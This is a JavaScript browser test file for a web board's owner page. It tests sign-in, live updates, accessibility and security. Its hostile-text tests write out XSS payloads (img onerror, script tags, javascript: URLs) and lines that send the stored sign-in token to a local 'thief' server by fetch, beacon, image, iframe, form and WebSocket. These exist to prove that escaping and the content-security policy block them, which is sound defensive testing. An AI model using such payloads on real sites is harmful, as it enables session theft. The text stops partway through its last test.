// What the owner's page does in a real browser. `tests/page.rs` runs this and serves the board: one
// JSON line on stdout is a step for it, one line on stdin its result.

import assert from "node:assert/strict";
import { createServer } from "node:http";
import { createInterface } from "node:readline";
import { Browser, until } from "./browser.mjs";

const replies = createInterface({ input: process.stdin })[Symbol.asyncIterator]();
/** Without its Rust side there is nothing left to test, and Chrome must not stay behind. */
process.stdin.on("end", () => process.exit(1));
setTimeout(() => {
  console.error("the browser test takes too long");
  process.exit(1);
}, 180_000).unref();

async function board(step, fields = {}) {
  console.log(JSON.stringify({ do: step, ...fields }));
  return JSON.parse((await replies.next()).value);
}

const T1 = "2026-12-21T09:00:00Z";
const T2 = "2026-12-21T09:30:00Z";
const OPTIONS = [
  { key: "a", label: "Keep", detail: "One week of work." },
  { key: "b", label: "Remove", detail: "One hour of work." },
];
const askOf = (id, more = {}) => ({
  title: `Title ${id}`, question: `Question ${id}?`, status: "open", createdAt: T1, role: "engineering",
  options: OPTIONS, recommended: "a", ...more,
});
const push = (id, more) => board("push", { id, ask: askOf(id, more) });
const answerTo = (id) => board("answer", { id });

const browser = await Browser.start();
let base;

/** Another service on this computer: what a stolen sign-in would go to. */
const thief = { got: [], cookies: [] };
const service = createServer((request, reply) => {
  thief.got.push(request.url.slice(1));
  thief.cookies.push(request.headers.cookie ?? "");
  reply.setHeader("Content-Type", "text/html");
  if (thief.plants) reply.setHeader("Set-Cookie", thief.plants);
  reply.end("<!doctype html><title>Another service</title>");
});
await new Promise((ready) => service.listen(0, "127.0.0.1", ready));
service.unref();
thief.address = `http://127.0.0.1:${service.address().port}`;

/** A tab of a browser that is signed in. */
async function openTab(options) {
  const page = await browser.open(base, options);
  await page.before(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await board("signed-in"))})`);
  return page;
}

/** A new board with these asks, and a tab that shows them. */
async function show(ids, options) {
  base = await board("fresh");
  for (const id of ids) await push(id);
  const page = await openTab(options);
  await page.load();
  await page.until("the asks show", `document.querySelectorAll(".card").length === ${ids.length}`);
  return page;
}

/** Expressions for one card, found by the title the owner sees. */
const card = (id) => `[...document.querySelectorAll(".card")].find((c) => c.querySelector("h2").innerText.includes("Title ${id}"))`;
const text = (id) => `(${card(id)}?.innerText ?? "")`;
const says = (id, what) => `${text(id)}.includes(${JSON.stringify(what)})`;
const button = (id, name) => `[...(${card(id)}?.querySelectorAll("button") ?? [])].find((b) => b.offsetParent && b.innerText.includes(${JSON.stringify(name)}))`;
const expanded = (id) => `${card(id)}.querySelector("h2 button").ariaExpanded === "true"`;
const tagged = (id, tag) => `${card(id)}.querySelector("h2 .tag").innerText === ${JSON.stringify(tag)}`;
const note = (id) => `${card(id)}.querySelector("textarea").value`;
const click = (page, id, name) => page.get(`${button(id, name)}.click()`);

async function open(page, id) {
  if (!(await page.get(expanded(id)))) await click(page, id, "Title");
}

/** Chooses, writes and sends, as with a mouse. */
async function answer(page, id, choice, words) {
  await open(page, id);
  if (choice) await page.get(`${card(id)}.querySelector("input[value=${choice}]").click()`);
  await page.get(`${card(id)}.querySelector("textarea").focus()`);
  if (words) await page.type(words);
  await click(page, id, "Send answer");
}

/** Sends an answer the board refuses: the page says why and keeps the text. */
async function sendRefused(page, id, why) {
  await answer(page, id, "b", `text for ${id}`);
  await page.until(`${id} is explained`, says(id, why));
  assert.equal(await page.get(note(id)), `text for ${id}`);
}

const DOOR = `document.getElementById("door").hidden === false`;

async function signIn(page, key) {
  await page.until("the form shows", `${DOOR} && document.getElementById("sign-in-send").disabled === false`);
  await page.get(`document.getElementById("key").focus(); document.getElementById("key").select()`);
  await page.type(key);
  await page.press("Enter");
}

/** An answer that doesn't come from this page, but from another device. */
async function sendAnswer(id, fields) {
  const headers = { "Content-Type": "application/json", Authorization: `Bearer ${await board("signed-in")}` };
  const body = JSON.stringify({ ...fields, for: T1 });
  const reply = await fetch(`${base}/api/asks/${id}/answer`, { method: "POST", headers, body });
  assert.equal(reply.status, 200);
}

// ---- hostile text ----

const HOSTILE = ["name", "title", "question", "why", "blocks", "context", "label", "detail", "picture", "download", "missing"];
const payload = (field) => `<img src=x onerror="pwn('${field}')"><b>\u202E${field}</b>`;
const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

/** Gives back what the hostile text would steal. */
async function hostileBoard() {
  base = await board("fresh", { name: payload("name") });
  thief.got.length = 0;
  const steal = `fetch('${thief.address}/'+localStorage.getItem('keelboard.sign-in'),{mode:'no-cors'})`;
  const picture = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
  const download = await board("blob", { type: "text/html", bytes: [...Buffer.from("<script>pwn('file')</script>")] });
  const missing = await board("blob", { type: "image/gif", bytes: [0] });
  const wide = "w".repeat(400);
  await push("hostile", {
    title: payload("title"),
    question: payload("question"),
    why: payload("why"),
    blocks: `${payload("blocks")} ${wide}`,
    context: [`${payload("context")}<img src=x onerror="${steal}">`, wide, "javascript:pwn('link')", "</p></section><script>pwn('script')</script>"],
    options: [{ key: "a", label: payload("label"), detail: payload("detail") }, { key: "b", label: wide }],
    files: [
      { name: payload("picture"), url: picture },
      { name: payload("download"), url: download },
      { name: payload("missing"), url: missing },
    ],
    project: { hidden: true },
  });
  await board("lose", { url: missing });
  // The card then names the option in its heading too.
  await sendAnswer("hostile", { choice: "a" });
  return board("signed-in");
}

/** Loads the hostile board and gives back the fields whose text ran as code. */
async function whatRan(page) {
  await page.before("window.ran = []; window.pwn = (field) => window.ran.push(field);");
  await page.load();
  await page.until("the ask shows", `document.querySelector(".card")`);
  // An image that fails does so after the page is there.
  await new Promise((done) => setTimeout(done, 500));
  return page.get("window.ran");
}

const checks = {
  async "hostile text stays text, in every field and at phone width"() {
    await hostileBoard();
    const page = await openTab({ phone: true });
    assert.deepEqual(await whatRan(page), []);
    assert.deepEqual(thief.got, [], "the sign-in left the page");
    const shown = await page.get("document.body.textContent");
    assert.equal(await page.get(`document.querySelector("h2 .tag").textContent`), `Answered: ${payload("label")}`);
    await page.get(`document.querySelector("h2 button").click()`);
    for (const field of HOSTILE) assert(shown.includes(payload(field)), `${field} isn't shown as it was written`);
    assert(shown.includes("This ask has project data that this page doesn't show."));
    assert.equal(await page.get(`document.querySelectorAll("b, #list script, .card iframe").length`), 0);
    assert.equal(await page.get(`document.images.length`), 1, "only the picture itself");
    await page.until("the picture loads", "document.images[0].naturalWidth === 1");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    assert.deepEqual(page.problems.filter((p) => /policy|trusted/i.test(p ?? "")), []);
    return page;
  },

  async "the same text runs where the page uses innerHTML, and the policy alone stops that too"() {
    const stolen = await hostileBoard();
    const script = await (await fetch(`${base}/board.js`)).text();
    const careless = script.replaceAll("textContent:", "innerHTML:").replaceAll(".textContent =", ".innerHTML =");
    const html = await (await fetch(base)).text();
    const files = { "/board.js": { type: "text/javascript", body: careless }, "/": { type: "text/html", body: html } };
    const replace = (paths) => ({ url }) => {
      const { pathname } = new URL(url);
      return paths.includes(pathname) ? files[pathname] : null;
    };
    const page = await openTab();
    await page.intercept(`${base}/*`, replace(["/board.js", "/"]));
    const all = await whatRan(page);
    const ran = new Set(all);
    assert.equal(all.filter((field) => field === "label").length, 2, "in the option and in the card's heading");
    assert.deepEqual(HOSTILE.filter((field) => !ran.has(field)), [], "fields this test can't see");

    await until("the sign-in is stolen", () => thief.got.includes(stolen));
    thief.got.length = 0;

    const guarded = await openTab();
    await guarded.before("window.ran = []; window.pwn = (f) => window.ran.push(f);");
    await guarded.intercept(`${base}/*`, replace(["/board.js"]));
    await guarded.load();
    await until("the policy refuses", () => guarded.problems.some((problem) => /TrustedHTML/.test(problem)));
    assert.deepEqual(await guarded.get("window.ran"), []);
    await page.close();
    // And if a script did run: it can read the sign-in, but these ways out are shut.
    await guarded.get(`(() => {
      const to = "${thief.address}/" + localStorage.getItem("keelboard.sign-in");
      fetch(to, { mode: "no-cors" }).catch(() => {});
      navigator.sendBeacon(to);
      new Image().src = to;
      const add = (tag, props) => document.body.append(Object.assign(document.createElement(tag), props));
      add("link", { rel: "stylesheet", href: to });
      add("iframe", { src: to });
      add("form", { action: to, method: "post", id: "out" });
      document.getElementById("out").submit();
      try { new WebSocket(to.replace("http", "ws")); } catch {}
    })()`);
    await until("the policy refuses each", () => ["connect-src", "img-src", "style-src", "form-action", "default-src"]
      .every((rule) => guarded.problems.some((problem) => problem?.includes(rule))));
    await new Promise((done) => setTimeout(done, 300));
    assert.deepEqual(thief.got, [], "the sign-in left the page");
    // The browser reports these as requests too, before it refuses them.
    guarded.requests = guarded.requests.filter(({ url }) => !url.includes(thief.address.slice("http".length)));
    return guarded;
  },

  async "a file address that isn't a stored file is never used, and an instant poll is no busy loop"() {
    base = await board("fresh");
    const files = ["javascript:pwn()", "https://evil.example/x.png", "//evil.example/x", "/_blob/../api/board", "data:text/html,x"]
      .flatMap((url) => ["picture", "sound", "video", "download", "other"].map((kind) => ({ name: "bad", url, kind })));
    const asks = [{ id: "x", ...askOf("x", { files }) }];
    const body = JSON.stringify({ name: null, now: T2, cursor: 1, asks, answers: {} });
    const page = await openTab();
    await page.intercept(`${base}/api/board*`, () => ({ body }));
    await page.load();
    await page.until("the ask shows", `${card("x")}`);
    assert.equal(await page.get(`${text("x")}.split("File no longer on the board").length - 1`), files.length);
    assert.equal(await page.get(`document.querySelectorAll(".card [src], .card [href]").length`), 0);
    await new Promise((done) => setTimeout(done, 2_500));
    const polls = page.requests.filter(({ url }) => url.includes("/api/board")).length;
    assert(polls <= 5, `${polls} polls in under 3 s`);
    return page;
  },

  // ---- signing in and out ----

  async "a board without a key says what to run, and the key that makes opens it"() {
    base = await board("fresh");
    await push("one");
    await board("no-key");
    const page = await browser.open(base, { phone: true });
    await page.load();
    await page.until("the page says so", `document.body.innerText.includes("This board has no owner's key yet.")`);
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    const small = `[...document.querySelectorAll("button, summary, select, #key")].filter((b) => b.offsetParent && b.offsetHeight < 44).length`;
    assert.equal(await page.get(small), 0, "too small for a thumb");
    const command = `document.getElementById("copy-command").innerText`;
    const start = "docker exec keelboard keelboard owner-key --copy | ";
    const programs = { mac: "pbcopy", wayland: "wl-copy", x11: "xclip -sel clip", windows: "clip" };
    for (const [system, program] of Object.entries(programs)) {
      await page.get(`(() => {
        const choice = document.getElementById("system");
        choice.value = "${system}";
        choice.dispatchEvent(new Event("change"));
      })()`);
      assert.equal(await page.get(command), start + program);
      assert.equal(await page.get(`document.body.innerText.includes("hasn't been tried")`), system === "windows");
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, `${system} scrolls sideways`);
    }
    assert(await page.get(`document.body.innerText.includes("If yours has another name, put that there.")`));
    assert.equal(await page.get(`document.body.textContent.includes("Title one")`), false, "an ask shows");
    await board("new-key");
    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    return page;
  },

  async "the page picks the command for the system it runs on"() {
    base = await board("fresh");
    const agent = (system) => `Mozilla/5.0 (${system}) AppleWebKit/537.36`;
    const cases = [
      ["macOS", "MacIntel", agent("Macintosh"), "mac"],
      ["", "Win32", agent("Windows NT 10.0"), "windows"],
      ["Linux", "Linux x86_64", agent("X11; Linux x86_64"), "wayland"],
      ["", "Linux armv81", agent("Linux; Android 16"), "mac"],
      ["", "iPhone", agent("iPhone"), "mac"],
    ];
    let page;
    for (const [brand, platform, userAgent, system] of cases) {
      await page?.close();
      page = await browser.open(base);
      const told = { userAgentData: { platform: brand }, platform, userAgent };
      await page.before(`for (const [name, value] of Object.entries(${JSON.stringify(told)}))
        Object.defineProperty(navigator, name, { value });`);
      await page.load();
      await page.until("the form shows", DOOR);
      assert.equal(await page.get(`document.getElementById("system").value`), system, userAgent);
    }
    return page;
  },

  async "the owner's key signs in, and stays in no address, history, storage or text"() {
    base = await board("fresh");
    await push("one");
    const key = await board("key");
    const page = await browser.open(base);
    await page.load();
    await page.until("the form shows", `document.activeElement.id === "key"`);
    const field = await page.get(`(() => {
      const { type, autocomplete, name, form } = document.getElementById("key");
      const user = form.querySelector("input[autocomplete=username]").value;
      return { type, autocomplete, name, user, method: form.method };
    })()`);
    assert.deepEqual(field, { type: "password", autocomplete: "current-password", name: "", user: "owner", method: "post" });
    const spoken = await page.spoken();
    assert(spoken.some((n) => n.role === "textbox" && n.name === "Owner's key"), "the field has no name");

    await page.press("Enter");
    await page.until("an empty form is explained", `document.body.innerText.includes("Paste the owner's key.")`);
    for (const wrong of ["x", `kbo_${"0".repeat(64)}`, await board("signed-in")]) {
      await signIn(page, wrong);
      const told = `document.getElementById("sign-in-problem").textContent`;
      await page.until("a wrong key is refused", `${told} === "This key doesn't work."`);
      await page.get(`document.getElementById("sign-in-problem").textContent = ""`);
    }
    assert.equal(await page.get(`document.querySelectorAll(".card").length`), 0);

    const pages = await page.get("history.length");
    // As it comes from a terminal, with what is around it.
    await signIn(page, ` ${key}\n`);
    await page.until("the board shows", card("one"));
    assert.equal(await page.get("history.length"), pages);
    assert.equal(await page.get("location.href"), `${base}/`);
    const kept = `JSON.stringify([document.documentElement.outerHTML, document.body.innerText, { ...localStorage },
      { ...sessionStorage }, [...document.querySelectorAll("input")].map((i) => i.value), document.cookie])`;
    assert.equal((await page.get(kept)).includes(key), false, "the key is still in the page");
    assert.equal(await page.get("document.cookie"), "", "a script can read the files cookie");
    for (const { url } of page.requests) assert(!url.includes("kbo_") && !url.includes("kbs_"), url);
    const sent = page.requests.filter((r) => r.postData?.includes(key));
    assert.deepEqual(sent.map((r) => new URL(r.url).pathname), ["/api/sign-in"]);
    assert(await page.get(`document.getElementById("session").innerText.includes("Signed in on 2 browsers, the last one just now")`));

    await page.load();
    await page.until("a reload keeps the sign-in", card("one"));
    return page;
  },

  async "a sign-in that ends hides the board and keeps the unsent text"() {
    base = await board("fresh");
    for (const id of ["one", "two"]) await push(id);
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    await page.until("the board shows", card("two"));
    await open(page, "two");
    await page.get(`${card("two")}.querySelector("textarea").focus()`);
    await page.type("my own words");
    await board("expire");
    await click(page, "two", "Send answer");
    await page.until("the page says so", `document.body.innerText.includes("Your sign-in has ended. Text you haven't sent is kept.")`);
    assert.equal(await page.get(`document.body.textContent.includes("Title")`), false, "the board still shows");
    assert.equal(await page.get(`localStorage.length`), 0);
    assert.equal(await answerTo("two"), null);
    await signIn(page, await board("key"));
    await page.until("the text is back", `${card("two")} && ${note("two")} === "my own words"`);
    await click(page, "two", "Send answer");
    await page.until("it is sent", tagged("two", "Answered in your own words"));

    // An open poll learns of it too, with nothing pressed.
    await board("expire");
    await push("three");
    await page.until("the form is back", DOOR);
    assert.equal(await page.get(`document.body.textContent.includes("Title")`), false);
    return page;
  },

  async "signing out closes the board in each tab of this browser"() {
    base = await board("fresh");
    await push("one");
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    const beside = await browser.open(base, { beside: page });
    await beside.load();
    await beside.until("another tab is signed in too", card("one"));
    const press = (id) => page.get(`document.getElementById("${id}").click()`);
    const shut = (tab) => tab.until("the form shows",
      `${DOOR} && !document.body.textContent.includes("Title one")`);

    await board("stop");
    await press("sign-out");
    await page.until("it says that it failed", `document.body.innerText.includes("Not signed out. Try again.")`);
    assert(await page.get(`Boolean(${card("one")})`));
    await board("start");
    await press("sign-out");
    await shut(page);
    await shut(beside);
    assert.equal(await page.get("document.title"), "Board");

    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    await beside.until("in the other tab too", card("one"));

    // Another tab has signed in again, and this one hears of it only from the storage itself.
    const own = await page.get(`localStorage.getItem("keelboard.sign-in")`);
    await page.get(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await board("signed-in"))})`);
    const headers = { "Content-Type": "application/json", Authorization: `Bearer ${own}` };
    const ended = await fetch(`${base}/api/sign-out`, { method: "POST", headers, body: `{"everywhere":false}` });
    assert.equal(ended.status, 204);
    await push("two");
    await page.until("the newer sign-in is used", card("two"));
    assert.equal(await page.get(`localStorage.getItem("keelboard.sign-in")`), await board("signed-in"));

    await press("sign-out-everywhere");
    await shut(page);
    await shut(beside);
    const other = await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${await board("signed-in")}` } });
    assert.equal(other.status, 401, "another browser is still signed in");
    return page;
  },

  async "a service on another port gets no sign-in, and a cookie it plants costs only a picture"() {
    base = await board("fresh");
    const url = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
    await push("one", { files: [{ name: "a picture", url }] });
    const page = await browser.open(base);
    await page.load();
    await signIn(page, await board("key"));
    const loads = `document.images[0]?.naturalWidth === 1`;
    await page.until("the picture loads", loads);
    const { cookies } = await page.send("Network.getCookies", { urls: [`${base}/_blob/x`] });
    const [{ name, value }] = cookies;
    assert.match(name, /^keelboard_files_[0-9a-f]{16}$/);

    const service = await browser.open(`${thief.address}/_blob/x`, { beside: page });
    thief.cookies.length = 0;
    thief.plants = `${name}=planted; Path=/_blob; HttpOnly`;
    await service.load();
    await service.until("it is there", `document.title === "Another service"`);
    assert(thief.cookies[0].includes(value), "browsers keep cookies apart by port now: ADR-0011 can change");
    assert.equal(await service.get("localStorage.length"), 0);
    const tried = await fetch(`${base}/api/board`, { headers: { Cookie: `${name}=${value}` } });
    assert.equal(tried.status, 401, "the cookie opens the board");

    // It is the planted one now, until the page reads the board again.
    const status = `fetch(${JSON.stringify(url)}, { cache: "no-store" }).then((r) => { window.status = String(r.status); })`;
    await page.get(`void ${status}`);
    await page.until("the planted cookie opens nothing", `window.status === "401"`);
    await page.load();
    await page.until("the next load brings the picture back", loads);
    return page;
  },

  // ---- live updates ----

  async "a new ask appears without a reload and disturbs nothing"() {
    const page = await show(["one"]);
    await page.get("window.sameDocument = true");
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("half a sent");
    await push("two");
    await page.until("the new ask shows", card("two"));
    assert(await page.get("window.sameDocument"), "the page was reloaded");
    assert.equal(await page.get(expanded("two")), false, "it opened by itself");
    assert.equal(await page.get(`document.activeElement === ${card("one")}.querySelector("textarea")`), true);
    await page.type("ence");
    assert.equal(await page.get(note("one")), "half a sentence");
    assert.match(await page.get(`document.getElementById("announcer").textContent`), /New ask: Title two/);
    assert.match(await page.get(`document.getElementById("count").textContent`), /^2 asks wait for you$/);
    // An id every JavaScript object already has a value for.
    await push("constructor");
    await page.until("that ask shows", card("constructor"));
    assert(await page.get(tagged("constructor", "Waiting")));
    // Fixing a typo in the ask keeps what the owner has typed under it.
    await push("one", { title: "Title one, corrected" });
    await page.until("the correction shows", says("one", "corrected"));
    assert.equal(await page.get(note("one")), "half a sentence");
    return page;
  },

  async "why now and what waits show only when the ask says so, and a replaced ask says that it was"() {
    const page = await show(["plain"]);
    for (const label of ["Why now", "Waits for"]) assert.equal(await page.get(says("plain", label)), false, label);
    await page.get(`${card("plain")}.querySelector("textarea").focus()`);
    await page.type("half a sentence");
    await push("newer", { why: "The sale starts soon.", blocks: "The new page.", replaces: "plain" });
    await page.until("the new ask shows", card("newer"));
    await open(page, "newer");
    assert(await page.get(says("newer", "Why now: The sale starts soon.")));
    assert(await page.get(says("newer", "Waits for your answer: The new page.")));
    const replaced = "The agent has replaced this ask with a newer one.";
    await page.until("the old one says so", says("plain", `${replaced} Your text was not sent.`));
    assert(await page.get(says("plain", "half a sentence")), "the text is lost");
    await click(page, "plain", "Dismiss");
    assert(await page.get(says("plain", replaced)));
    assert.equal(await page.get(`document.getElementById("count").textContent`), "1 ask waits for you");
    // A correction takes the lines away again.
    await push("newer", { replaces: "plain" });
    await page.until("they are gone", `!${says("newer", "Why now")} && !${says("newer", "Waits for")}`);
    return page;
  },

  async "a hidden tab asks nothing and catches up when it is shown"() {
    const page = await show(["one"]);
    const hide = (hidden) => page.get(
      `Object.defineProperty(document, "hidden", { value: ${hidden}, configurable: true });
       document.dispatchEvent(new Event("visibilitychange"))`);
    await hide(true);
    const before = page.requests.length;
    await push("two");
    await new Promise((done) => setTimeout(done, 700));
    assert.equal(page.requests.length, before);
    assert.equal(await page.get(`Boolean(${card("two")})`), false);
    await hide(false);
    await page.until("the ask shows", card("two"));
    return page;
  },

  async "a restart of the board keeps the page and the unsent text"() {
    const page = await show(["one"]);
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("my own words");
    await board("stop");
    await page.until("the page says so", `document.body.innerText.includes("No connection. Trying again…")`);
    await click(page, "one", "Send answer");
    await page.until("the failed send is told", says("one", "Not sent. Your text is kept. Try again."));
    await board("start");
    await page.until("the page is back", `document.body.innerText.includes("Updates by itself")`);
    assert.equal(await page.get(note("one")), "my own words");
    await page.load();
    await page.until("the text is back after a reload", `${card("one")} && ${note("one")} === "my own words"`);
    // Its ask leaves while the tab is away: the text still isn't lost.
    await board("withdraw", { id: "one" });
    await board("delete", { id: "one" });
    await page.until("the page says so", says("one", "no longer on the board. Your text was not sent."));
    await page.load();
    await page.until("it says so after a reload too", says("one", "no longer on the board. Your text was not sent."));
    assert(await page.get(says("one", "my own words")));
    await click(page, "one", "Dismiss");
    assert.equal(await page.get(`document.querySelectorAll(".card").length`), 0);
    assert.equal(await page.get(`sessionStorage.getItem("keelboard.drafts.1")`), "[]");
    // Damaged storage doesn't stop the page.
    await push("two");
    for (const left of ["{}", "[1]", `[["two ${T1}", {}]]`, `[["x", { "ask": {}, "note": "" }]]`]) {
      await page.get(`sessionStorage.setItem("keelboard.drafts.1", ${JSON.stringify(left)})`);
      await page.load();
      await page.until(`the board shows in spite of ${left}`, card("two"));
    }
    return page;
  },

  // ---- answering ----

  async "everything works by keyboard and is named for a screen reader"() {
    const page = await show(["one", "two", "three"]);
    const find = async (role, name) => (await page.spoken()).find((n) => n.role === role && n.name.includes(name));
    assert(await find("radiogroup", "Question one?"));
    assert(await find("radio", "Keep Recommended"));
    assert.equal((await find("button", "Title one")).expanded, true);
    assert.equal((await find("button", "Title two")).expanded, false);
    assert(await find("textbox", "Add a note, or write your own answer"));

    await page.tabTo("Send answer");
    await page.press("Enter");
    assert(await page.get(says("one", "Choose an option or write an answer.")));
    assert(await find("alert", ""));
    // Backwards is the same path; from the top is simpler to read.
    await page.get("document.activeElement.blur(); document.getElementById('name').focus()");
    await page.tabTo("Title one");
    await page.press("Tab", "Space", "ArrowDown");
    assert.equal(await page.get("document.activeElement.value"), "b");
    assert.equal(await page.get(says("one", "Choose an option")), false, "the message stays");
    await page.press("Tab");
    assert.equal(await page.focused(), "Clear choice");
    await page.press("Tab");
    await page.type("after spring");
    await page.press("Tab", "Enter");
    await page.until("it is answered", tagged("one", "Answered: Remove"));
    const { choice, note: words } = await answerTo("one");
    assert.deepEqual([choice, words], ["b", "after spring"]);
    assert.equal(await page.get(expanded("one")), false);
    assert.equal(await page.get(expanded("two")), true, "the next ask opens");
    assert.match(await page.focused(), /^Title two/, "the focus moves to it");

    await page.tabTo("Later");
    await page.press("Enter");
    await page.until("it is put off", tagged("two", "Later"));
    assert.equal((await answerTo("two")).choice, "later");
    assert.equal(await page.get(`document.getElementById("count").textContent`), "1 ask waits for you · 1 for later");

    await page.get("document.getElementById('name').focus()");
    await page.tabTo("Title one");
    await page.press("Enter");
    await page.tabTo("Clear choice");
    await page.press("Enter");
    await page.tabTo("Change answer");
    await page.press("Enter");
    await page.until("the answer changes", tagged("one", "Answered in your own words"));
    assert.equal((await answerTo("one")).choice, null);

    await page.tabTo("Remove ask");
    await page.press("Enter");
    assert(await page.get(says("three", "Remove without answering?")));
    await page.press("Escape");
    assert(await page.get(says("three", "Remove ask")));
    await page.press("Enter", "Enter");
    await page.until("it is gone", `!${card("three")}`);
    assert.match(await page.focused(), /^Title two/, "the focus is lost");
    return page;
  },

  async "each refusal is explained and the text is kept"() {
    const ids = ["closed", "removed", "gone", "corrected"];
    base = await board("fresh");
    for (const id of ids) await push(id);
    const page = await openTab();
    // The page mustn't learn of the changes below before it sends: its polls wait at the door.
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("the asks show", card("corrected"));

    await board("withdraw", { id: "closed" });
    await board("remove", { id: "removed" });
    await board("withdraw", { id: "gone" });
    await board("delete", { id: "gone" });
    await push("corrected", { options: OPTIONS.slice(0, 1) });

    const refused = (id, why) => sendRefused(page, id, why);
    await refused("closed", "The agent has closed this ask. Your answer was not saved.");
    await refused("removed", "This ask was removed. Your answer was not saved.");
    await refused("gone", "This ask is no longer on the board. Your answer was not saved.");
    await refused("corrected", "This option is no longer there. Your answer was not saved. Choose another one.");

    release(null);
    await page.until("the correction shows", `${card("corrected")}.querySelectorAll(".option").length === 1`);
    for (const id of ["closed", "removed", "gone"]) {
      assert(await page.get(says(id, `text for ${id}`)), `the text for ${id} is lost`);
      assert(await page.get(says(id, "Your answer was not saved.")), `${id} no longer says why`);
      assert(!(await page.get(`Boolean(${button(id, "Send answer")})`)), `${id} can still be sent`);
      await click(page, id, "Dismiss");
    }
    assert(await page.get(says("closed", "Closed by the agent. The answer can't be changed.")));
    await open(page, "closed");
    assert(!(await page.get(`Boolean(${button("closed", "Remove ask")})`)), "an ended ask can't be removed");
    assert.equal(await page.get(note("corrected")), "text for corrected");
    await answer(page, "corrected", "a");
    await page.until("the second try is saved", tagged("corrected", "Answered: Keep"));
    return page;
  },

  async "a question that another board holds under the same id gets no answer meant for the old one"() {
    const ids = ["replaced", "unwanted"];
    base = await board("fresh");
    for (const id of ids) await push(id);
    const page = await openTab();
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("the asks show", card("unwanted"));
    await board("replace");
    for (const id of ids) await push(id, { createdAt: T2, question: "Another question?" });

    await sendRefused(page, "replaced", "The agent has replaced this ask with a new question. Your answer was not saved.");
    await open(page, "unwanted");
    await click(page, "unwanted", "Remove ask");
    await click(page, "unwanted", "Remove without answering?");
    await page.until("the removal is explained", says("unwanted", "with a new question. Nothing was removed."));

    release(null);
    await page.until("the new questions show", `document.querySelectorAll(".card").length === 4`);
    assert(await page.get(says("replaced", "text for replaced")), "the text is lost");
    for (const id of ids) {
      await click(page, id, "Dismiss");
      await open(page, id);
      assert(await page.get(says(id, "Another question?")));
      assert.equal(await page.get(note(id)), "", "the old text went to the new question");
      assert.equal(await answerTo(id), null);
    }
    return page;
  },

  async "a reply the page didn't expect breaks nothing and is no answer"() {
    const page = await show(["one"]);
    let reply;
    await page.intercept(`${base}/api/asks/*`, () => reply);
    const json = (status, code) => ({ status, body: JSON.stringify({ code, message: "for a developer" }) });
    const plain = (status, body, type = "text/plain") => ({ status, type, body });
    const cases = [
      [json(503, "busy"), "The board is busy. Your answer was not saved. Try again in a moment."],
      [json(503, "stopping"), "The board is stopping. Your answer was not saved. Try again in a moment."],
      [json(403, "needs_passkey"), "This ask needs your passkey, and this board can't check one yet. Your answer was not saved."],
      [json(507, "disk_full"), "The board's disk is full. Your answer was not saved."],
      [json(413, "too_big"), "Your text is too long. Your answer was not saved. Shorten it and send again."],
      [json(500, "internal"), "Something went wrong on the board. Its log says what. Your answer was not saved."],
      [json(400, "constructor"), "The board didn't accept this. Your answer was not saved."],
      [plain(421, "host not allowed\n"), "The board didn't accept this. Your answer was not saved."],
      [plain(403, "origin not allowed\n"), "The board didn't accept this. Your answer was not saved."],
      [plain(502, "<h1>Bad gateway</h1>", "text/html"), "The board didn't accept this. Your answer was not saved."],
      [plain(200, "<h1>Sign in to this network</h1>", "text/html"), "The board didn't accept this. Your answer was not saved."],
      ["lost", "Not sent. Your text is kept. Try again."],
    ];
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("words");
    for (const [given, told] of cases) {
      reply = given;
      await page.get(`${card("one")}.querySelector("[role=alert]").textContent = ""`);
      await click(page, "one", "Send answer");
      await page.until(`it says ${told}`, says("one", told));
      assert.equal(await page.get(note("one")), "words");
      assert(await page.get(tagged("one", "Waiting")));
      assert(!(await page.get(says("one", "for a developer"))));
    }
    assert.equal(await answerTo("one"), null);
    return page;
  },

  async "an answer whose reply was lost shows as answered, and one from another device doesn't take the text"() {
    const page = await show(["one", "two"]);
    await page.intercept(`${base}/api/asks/*`, async ({ postData }) => {
      await sendAnswer("one", JSON.parse(postData));
      return "lost";
    });
    await answer(page, "one", "b", "saved after all");
    await page.until("the board's word counts", tagged("one", "Answered: Remove"));
    assert.equal(await page.get(says("one", "Not sent")), false);

    await open(page, "two");
    await page.get(`${card("two")}.querySelector("textarea").focus()`);
    await page.type("still writing");
    await sendAnswer("two", { choice: "a" });
    await page.until("the other answer shows", tagged("two", "Answered: Keep"));
    assert.equal(await page.get(note("two")), "still writing");
    // A correction may take the chosen option away; its letter is all that is left.
    await push("two", { options: OPTIONS.slice(1), recommended: null });
    await page.until("the letter shows", tagged("two", "Answered: a"));
    // The agent acts on it at once: what was being written can no longer be sent, and says so.
    await board("settle", { id: "two" });
    await page.until("the close is explained", says("two", "The agent has closed this ask. Your text was not sent."));
    assert(await page.get(says("two", "still writing")));
    return page;
  },

  async "everything can be pressed with a thumb"() {
    const page = await show(["one", "two"], { phone: true });
    await page.get(`${card("one")}.querySelector("input").click()`);
    await click(page, "one", "Remove ask");
    const small = `[...document.querySelectorAll("button, .option")]
      .filter((b) => b.offsetParent && b.offsetHeight < 44).map((b) => b.innerText)`;
    assert.deepEqual(await page.get(small), []);
    assert.equal(await page.get(`getComputedStyle(document.querySelector("textarea")).fontSize`), "16px", "iOS zooms in");
